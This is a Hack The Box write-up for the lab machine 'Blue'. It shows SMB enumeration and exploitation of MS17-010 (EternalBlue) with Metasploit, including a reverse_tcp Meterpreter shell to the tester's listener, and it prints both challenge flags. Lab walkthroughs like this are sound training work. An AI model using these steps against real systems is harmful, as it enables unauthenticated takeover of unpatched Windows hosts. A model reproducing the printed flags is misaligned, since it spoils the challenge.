---
title: "Hack The Box - Blue"
date: 2026-09-11 21:00:00 +0530
categories:
  - HackTheBox
  - Machines
tags:
  - Easy
  - Windows
  - Windows-7
  - smb
  - SMBv1
  - MS17-010
  - EternalBlue
  - Metasploit
---
# Hack The Box - Blue

Blue is a beginner-friendly Windows machine vulnerable to **MS17-010**, commonly known as **EternalBlue**.

The vulnerability exists in the SMBv1 implementation and allows unauthenticated remote code execution. In this machine, exploiting it gives us a shell running as `NT AUTHORITY\SYSTEM`, so no additional privilege escalation is required.

## Enumeration

The target IP was:

```text
10.129.7.175
```

I started by checking SMB using NetExec:

```bash
nxc smb 10.129.7.175
```

Output:

```text
SMB  10.129.7.175  445  HARIS-PC  [*] Windows 7 Professional 7601 Service Pack 1 x64
(name:HARIS-PC) (domain:haris-PC) (signing:False) (SMBv1:True) (Null Auth:True)
```

This immediately gives us some useful information:

* Windows 7 Professional SP1 x64
* SMB is exposed on port `445`
* SMBv1 is enabled
* SMB signing is disabled
* Null authentication is allowed

The important part is:

```text
SMBv1:True
```

Windows 7 systems running SMBv1 are strong candidates for **MS17-010 / EternalBlue**.

## Checking MS17-010

I opened Metasploit:

```bash
msfconsole
```

Then searched for MS17-010:

```text
search ms17-010
```

Metasploit returned several related modules, including:

```text
exploit/windows/smb/ms17_010_eternalblue
auxiliary/scanner/smb/smb_ms17_010
exploit/windows/smb/ms17_010_psexec
```

For this machine, I used the EternalBlue exploit:

```text
use exploit/windows/smb/ms17_010_eternalblue
```

The module automatically selected:

```text
windows/x64/meterpreter/reverse_tcp
```

as the payload.

## Configuring the Exploit

Set the target:

```text
set RHOSTS 10.129.7.175
```

Then set the VPN interface IP as the listener:

```text
set LHOST 10.10.14.116
```

The final important options were:

```text
RHOSTS => 10.129.7.175
RPORT  => 445
LHOST  => 10.10.14.116
LPORT  => 4444
```

Run the exploit:

```text
run
```

Metasploit first checked the machine:

```text
Host is likely VULNERABLE to MS17-010!
Windows 7 Professional 7601 Service Pack 1 x64 (64-bit)

The target is vulnerable.
```

It then performed the EternalBlue memory corruption attack against SMB.

The exploit succeeded:

```text
ETERNALBLUE overwrite completed successfully
```

and a Meterpreter session opened:

```text
Meterpreter session 1 opened
```

## Getting a Shell

From Meterpreter:

```text
shell
```

This dropped into a Windows command prompt.

Check the current user:

```cmd
whoami
```

Output:

```text
nt authority\system
```

We already have the highest local privilege on Windows.

So unlike many HTB machines, there is no separate privilege escalation phase here. EternalBlue directly gives us SYSTEM-level code execution.

## User Flag

Move into the users directory:

```cmd
cd \Users
dir
```

The machine contains:

```text
Administrator
haris
Public
```

Enter the `haris` user's desktop:

```cmd
cd C:\Users\haris\Desktop
dir
```

The user flag is stored in:

```text
user.txt
```

Read it:

```cmd
type user.txt
```

Output:

```text
472b2d09bb69e2b5b8c7fce8d8ed10af
```

## Root Flag

Since our shell is already running as `NT AUTHORITY\SYSTEM`, we can access the Administrator profile directly:

```cmd
cd C:\Users\Administrator\Desktop
dir
```

The root flag is located in:

```text
root.txt
```

Read it:

```cmd
type root.txt
```

Output:

```text
56a155dd988c51abf0739f40f4c8b3f9
```

## Attack Path

```text
SMB Enumeration
      ↓
Windows 7 SP1 + SMBv1
      ↓
Identify MS17-010
      ↓
Exploit EternalBlue
      ↓
Meterpreter Session
      ↓
NT AUTHORITY\SYSTEM
      ↓
Read user.txt and root.txt
```

The entire compromise happens because the machine exposes an outdated and vulnerable implementation of SMBv1. EternalBlue provides unauthenticated remote kernel-level code execution, resulting directly in SYSTEM access.
